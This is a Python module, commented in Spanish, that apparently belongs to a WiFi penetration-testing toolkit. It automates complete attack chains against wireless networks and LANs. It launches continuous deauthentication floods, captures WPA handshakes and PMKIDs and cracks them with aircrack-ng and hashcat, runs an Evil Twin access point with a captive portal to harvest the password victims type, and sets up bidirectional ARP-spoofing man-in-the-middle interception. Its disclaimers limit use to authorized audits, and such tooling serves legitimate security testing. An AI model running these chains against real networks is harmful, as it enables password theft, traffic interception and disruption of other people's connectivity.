#!/usr/bin/env python3
"""Ataques automatizados: cadenas completas de los flujos mas usados en pentest WiFi.

A diferencia de las opciones sueltas del menu principal (captura, deauth,
cracking, Evil Twin, ARP spoofing), esta seccion encadena esos pasos de
principio a fin con la minima intervencion del usuario. Son los flujos tipicos
de una auditoria:

  - Auto handshake WPA/WPA2 + crack: captura con airodump, deauth continuo para
    forzar la reconexion, deteccion automatica del handshake y crackeo con el
    diccionario incluido.
  - Auto PMKID + crack: captura sin clientes con hcxdumptool, conversion al
    formato hashcat 22000 y crackeo automatico.
  - Evil Twin automatizado: deauth continuo de la red real mientras se levanta
    el AP gemelo con portal cautivo, para capturar la clave que teclea la victima.
  - MITM ARP automatizado: activa el reenvio IP y monta el envenenamiento ARP
    bidireccional objetivo <-> gateway en un solo paso.

Para no duplicar logica, se reutilizan los helpers ya probados de los modulos
hermanos (attacks, crack, eviltwin, arpspoof). Este modulo solo orquesta.

Uso EXCLUSIVO en auditorias autorizadas sobre redes propias o con permiso
explicito por escrito.
"""

from __future__ import annotations

import os
import time
from pathlib import Path
from typing import Optional

from utilitis.terminal import launchInTerminal
from utilitis.common import (
    RED, GREEN, YELLOW, GRAY, BOLD, RESET,
    capturesPath, requireTools, runCommand, announce, shQuote,
)
from utilitis.attacks import prepareTarget
from utilitis.crack import hasHandshake, defaultWordlist, potfile
from utilitis.eviltwin import evilTwin
from utilitis.arpspoof import (
    defaultRoute, setIpForward, ipForwardStatus, askIp, launchSpoof,
)
from config.logEvent import logEvent


def _askDuration(prompt: str, default: int) -> int:
    """Pide una duracion en segundos, validando la entrada.

    Args:
        prompt: Texto a mostrar (sin el sufijo del valor por defecto).
        default: Valor devuelto si el usuario pulsa ENTER o escribe algo invalido.

    Returns:
        La duracion en segundos como entero positivo.
    """
    raw = input(f"{prompt} [{default}]: ").strip()
    if raw.isdigit() and int(raw) > 0:
        return int(raw)
    return default


def _stopProc(proc) -> None:
    """Detiene un proceso lanzado en terminal externa, tolerando fallos.

    Args:
        proc: Objeto devuelto por launchInTerminal, o None.
    """
    if not proc:
        return
    proc.terminate()
    try:
        proc.wait(timeout=3)
    except Exception:
        # El cierre es best-effort: si no confirma a tiempo seguimos igualmente.
        pass


def autoHandshakeCrack(target: Optional[dict]) -> None:
    """Captura el handshake WPA/WPA2 y lo crackea de forma automatica.

    Encadena airodump-ng (captura) con un deauth broadcast continuo que fuerza
    la reconexion de los clientes, sondea la captura hasta detectar un handshake
    valido (o agotar el tiempo) y, si lo consigue, lanza aircrack-ng con el
    primer diccionario disponible.

    Args:
        target: Red objetivo seleccionada (dict con essid/bssid/ch), o None.
    """
    if not requireTools("airodump-ng", "aireplay-ng", "aircrack-ng"):
        input("\nENTER para volver al menu...")
        return
    prep = prepareTarget(target)
    if not prep:
        input("\nENTER para volver al menu...")
        return
    iface, bssid, ch = prep

    outDir = capturesPath()
    safe = bssid.replace(":", "")
    outBase = outDir / f"auto_hs_{safe}"
    capFile = Path(f"{outBase}-01.cap")

    # Limpiamos restos de una ejecucion anterior para no analizar un .cap viejo.
    for old in outDir.glob(f"auto_hs_{safe}*"):
        try:
            os.remove(old)
        except OSError:
            pass

    maxWait = _askDuration("Tiempo maximo de captura en segundos", 90)

    print(f"\n{YELLOW}[*] Auto handshake contra {target['essid']} ({bssid}) canal {ch}.{RESET}")
    print(f"{GRAY}    airodump captura mientras un deauth continuo fuerza la reconexion.{RESET}")

    dumpProc = launchInTerminal(
        "Auto handshake: captura",
        f"airodump-ng --bssid {bssid} --channel {ch} --write {shQuote(str(outBase))} {iface}",
        keepOpen=True,
    )
    if not dumpProc:
        return

    deauthProc = launchInTerminal(
        "Auto handshake: deauth",
        f"aireplay-ng --deauth 0 -a {bssid} {iface}",
        keepOpen=True,
    )
    logEvent(f"Auto handshake iniciado contra {bssid} (maxWait={maxWait}s)")

    interval = 5
    waited = 0
    captured = False
    print(f"{GRAY}[*] Esperando handshake (sondeo cada {interval}s)...{RESET}")
    while waited < maxWait:
        time.sleep(interval)
        waited += interval
        # hasHandshake tolera el .cap a medio escribir (devuelve None mientras tanto).
        if capFile.exists() and hasHandshake(capFile) is True:
            captured = True
            break
        print(f"{GRAY}    {waited}s/{maxWait}s sin handshake todavia...{RESET}")

    _stopProc(deauthProc)
    _stopProc(dumpProc)
    time.sleep(1)

    if not captured:
        announce(
            "No se capturo un handshake valido en el tiempo dado. "
            "Reintenta con mas clientes conectados o mas tiempo.",
            level="WARN",
        )
        input("\nENTER para volver al menu...")
        return

    print(f"{GREEN}[+] Handshake capturado y verificado:{RESET} {capFile}")
    logEvent(f"Auto handshake capturado para {bssid}: {capFile}")

    wordlist = defaultWordlist()
    if not wordlist:
        announce(
            "No se encontro ningun diccionario por defecto. Captura guardada; "
            "crackeala con la opcion 18 indicando una ruta.",
            level="WARN",
        )
        input("\nENTER para volver al menu...")
        return

    keyFile = outDir / f"{capFile.stem}.key"
    print(f"\n{YELLOW}[*] Crackeando con {Path(wordlist).name}...{RESET}")
    launchInTerminal(
        "Auto handshake: crack",
        f"aircrack-ng -w {shQuote(str(wordlist))} -l {shQuote(str(keyFile))} "
        f"{shQuote(str(capFile))}",
        keepOpen=True,
    )
    logEvent(f"Auto crack (aircrack-ng) de {capFile.name} con {Path(wordlist).name}")
    print(f"{GRAY}[*] Si la clave aparece, quedara en {keyFile}{RESET}")
    input("\nENTER para volver al menu (la ventana de crack sigue abierta)...")


def autoPmkidCrack(target: Optional[dict]) -> None:
    """Captura un PMKID sin clientes y lo crackea de forma automatica.

    Encadena hcxdumptool (captura), hcxpcapngtool (conversion al formato hashcat
    22000) y hashcat (crackeo por diccionario). Util cuando el AP no tiene
    clientes conectados a los que deautenticar.

    Args:
        target: Red objetivo seleccionada (dict con essid/bssid/ch), o None.
    """
    if not requireTools("hcxdumptool", "hcxpcapngtool", "hashcat"):
        input("\nENTER para volver al menu...")
        return
    prep = prepareTarget(target)
    if not prep:
        input("\nENTER para volver al menu...")
        return
    iface, bssid, ch = prep

    outDir = capturesPath()
    safe = bssid.replace(":", "")
    pcap = outDir / f"auto_pmkid_{safe}.pcapng"
    if pcap.exists():
        try:
            pcap.unlink()
        except OSError:
            pass

    captureSecs = _askDuration("Tiempo de captura PMKID en segundos", 45)

    print(f"\n{YELLOW}[*] Auto PMKID contra {target['essid']} ({bssid}).{RESET}")
    print(f"{GRAY}    hcxdumptool capturara durante {captureSecs}s.{RESET}")

    proc = launchInTerminal(
        "Auto PMKID: captura",
        f"hcxdumptool -i {iface} -w {shQuote(str(pcap))} --rds=1",
        keepOpen=True,
    )
    if not proc:
        return
    logEvent(f"Auto PMKID iniciado contra {bssid} ({captureSecs}s)")

    time.sleep(captureSecs)
    _stopProc(proc)
    time.sleep(1)

    if not pcap.exists():
        announce("No se genero la captura PMKID.", level="ERROR")
        input("\nENTER para volver al menu...")
        return

    hashFile = outDir / f"auto_pmkid_{safe}.22000"
    runCommand(["hcxpcapngtool", "-o", str(hashFile), str(pcap)], timeout=120)
    if not (hashFile.exists() and hashFile.stat().st_size > 0):
        announce(
            "No se extrajo ningun PMKID/EAPOL valido. Reintenta acercandote al AP.",
            level="WARN",
        )
        input("\nENTER para volver al menu...")
        return

    print(f"{GREEN}[+] Hash PMKID exportado:{RESET} {hashFile}")
    logEvent(f"Auto PMKID exportado para {bssid}: {hashFile}")

    wordlist = defaultWordlist()
    if not wordlist:
        announce(
            "No se encontro ningun diccionario por defecto. Hash guardado; "
            "crackealo con la opcion 18.",
            level="WARN",
        )
        input("\nENTER para volver al menu...")
        return

    pot = shQuote(str(potfile()))
    print(f"\n{YELLOW}[*] Crackeando con hashcat y {Path(wordlist).name}...{RESET}")
    launchInTerminal(
        "Auto PMKID: crack",
        f"hashcat -m 22000 -a 0 --potfile-path {pot} "
        f"{shQuote(str(hashFile))} {shQuote(str(wordlist))}",
        keepOpen=True,
    )
    logEvent(f"Auto crack (hashcat) de {hashFile.name} con {Path(wordlist).name}")
    input("\nENTER para volver al menu (la ventana de crack sigue abierta)...")


def autoEvilTwin(target: Optional[dict]) -> None:
    """Levanta un Evil Twin mientras deautentica la red real en paralelo.

    Lanza un deauth broadcast continuo contra el AP legitimo (para empujar a los
    clientes hacia el gemelo) y a continuacion delega en el modulo Evil Twin
    existente, que gestiona el AP, el portal cautivo y la limpieza. Al cerrar el
    Evil Twin se detiene tambien el deauth.

    Requiere, idealmente, dos interfaces WiFi: una en modo monitor para el deauth
    y otra que soporte modo AP para el gemelo.

    Args:
        target: Red objetivo seleccionada (dict con essid/bssid/ch), o None.
    """
    if not requireTools("hostapd", "dnsmasq", "aireplay-ng"):
        input("\nENTER para volver al menu...")
        return
    prep = prepareTarget(target)
    if not prep:
        input("\nENTER para volver al menu...")
        return
    iface, bssid, ch = prep

    print(f"\n{YELLOW}[*] Evil Twin automatizado contra {target['essid']} ({bssid}).{RESET}")
    print(f"{GRAY}    Se lanza un deauth continuo de la red real y, en paralelo, el AP gemelo.{RESET}")
    print(f"{GRAY}    Necesitas una segunda interfaz con modo AP para el gemelo.{RESET}")

    deauthProc = launchInTerminal(
        "Auto Evil Twin: deauth red real",
        f"aireplay-ng --deauth 0 -a {bssid} {iface}",
        keepOpen=True,
    )
    if deauthProc:
        logEvent(f"Auto Evil Twin: deauth continuo contra {bssid}")

    try:
        # evilTwin es bloqueante: gestiona su propio ciclo de vida y limpieza.
        evilTwin(target)
    finally:
        _stopProc(deauthProc)
        if deauthProc:
            print(f"{GREEN}[+] Deauth de la red real detenido.{RESET}")


def autoMitmArp() -> None:
    """Monta un MITM ARP bidireccional activando el reenvio IP automaticamente.

    Equivale a encadenar, en un solo paso, el activar ip_forward y el spoofing
    bidireccional objetivo <-> gateway del menu de ARP spoofing. Sin reenvio IP
    el ataque seria un corte de conexion (DoS) en lugar de un MITM real.
    """
    if not requireTools("arpspoof"):
        print(f"{GRAY}    arpspoof forma parte del paquete dsniff (apt install dsniff).{RESET}")
        input("\nENTER para volver al menu...")
        return

    iface, gatewayIp = defaultRoute()
    if not iface:
        announce(
            "No hay ruta por defecto. Conecta la interfaz a la red (modo managed) "
            "antes de usar el MITM ARP.",
            level="WARN",
        )
        input("\nENTER para volver al menu...")
        return

    print(f"\n{BOLD}MITM ARP automatizado{RESET}")
    print(f"{YELLOW}[!] Tecnica disruptiva de capa 3. Solo con autorizacion expresa.{RESET}")
    print(f"{GRAY}    Interfaz detectada: {iface}  |  Gateway: {gatewayIp or 'desconocido'}{RESET}")

    gatewayIp = askIp("IP del gateway", default=gatewayIp)
    if not gatewayIp:
        input("\nENTER para volver al menu...")
        return
    targetIp = askIp("IP del objetivo")
    if not targetIp:
        input("\nENTER para volver al menu...")
        return

    if setIpForward(True):
        print(f"{GREEN}[+] Reenvio IP activado (necesario para un MITM real).{RESET}")
    else:
        announce(
            "No se pudo activar el reenvio IP; el ataque podria cortar la conexion "
            "del objetivo en lugar de interceptarla.",
            level="WARN",
        )

    print(f"{GRAY}[*] Recuerda desactivar el reenvio IP al terminar (menu 17, opcion 5).{RESET}")
    command = f"arpspoof -i {iface} -t {targetIp} -r {gatewayIp}"
    launchSpoof(
        "Auto MITM ARP (bidireccional)", "auto-arpspoof-mitm", command,
        f"{targetIp} <-> {gatewayIp} ({iface})",
    )


def autoAttacksMenu(target: Optional[dict]) -> None:
    """Menu interactivo de ataques automatizados (cadenas completas).

    Args:
        target: Red objetivo seleccionada en el menu principal (opcion 4), o None.
            Los flujos WiFi (handshake, PMKID, Evil Twin) la requieren; el MITM
            ARP trabaja sobre la LAN y no la necesita.
    """
    while True:
        os.system("cls" if os.name == "nt" else "clear")
        print(f"{BOLD}Ataques automatizados{RESET}")
        print(f"{YELLOW}[!] Cadenas completas. Uso exclusivo en auditorias autorizadas.{RESET}")
        targetLabel = (
            f"{GREEN}{target['essid']} [{target['bssid']}]{RESET}"
            if target else f"{GRAY}ninguno (selecciona con la opcion 4){RESET}"
        )
        print(f"{GRAY}Objetivo: {RESET}{targetLabel}")
        fwd = ipForwardStatus()
        fwdLabel = {"1": f"{GREEN}activado{RESET}", "0": f"{RED}desactivado{RESET}"}.get(
            fwd, f"{GRAY}desconocido{RESET}"
        )
        print(f"{GRAY}Reenvio IP (ip_forward): {RESET}{fwdLabel}")
        print("-" * 60)
        print(f"{GRAY}--- WiFi (requieren objetivo y modo monitor) ---{RESET}")
        print("1. Auto handshake WPA/WPA2 + crack")
        print("2. Auto PMKID (sin clientes) + crack")
        print("3. Evil Twin automatizado (deauth + AP gemelo)")
        print(f"{GRAY}--- LAN (modo managed, conectado a la red) ---{RESET}")
        print("4. MITM ARP automatizado (ip_forward + spoofing)")
        print("-" * 60)
        print("0. Volver")

        choice = input("\n--> ").strip()
        if choice in ("0", ""):
            return
        if choice == "1":
            autoHandshakeCrack(target)
        elif choice == "2":
            autoPmkidCrack(target)
        elif choice == "3":
            autoEvilTwin(target)
        elif choice == "4":
            autoMitmArp()
        else:
            print(f"{RED}Opcion no valida.{RESET}")
            time.sleep(1)
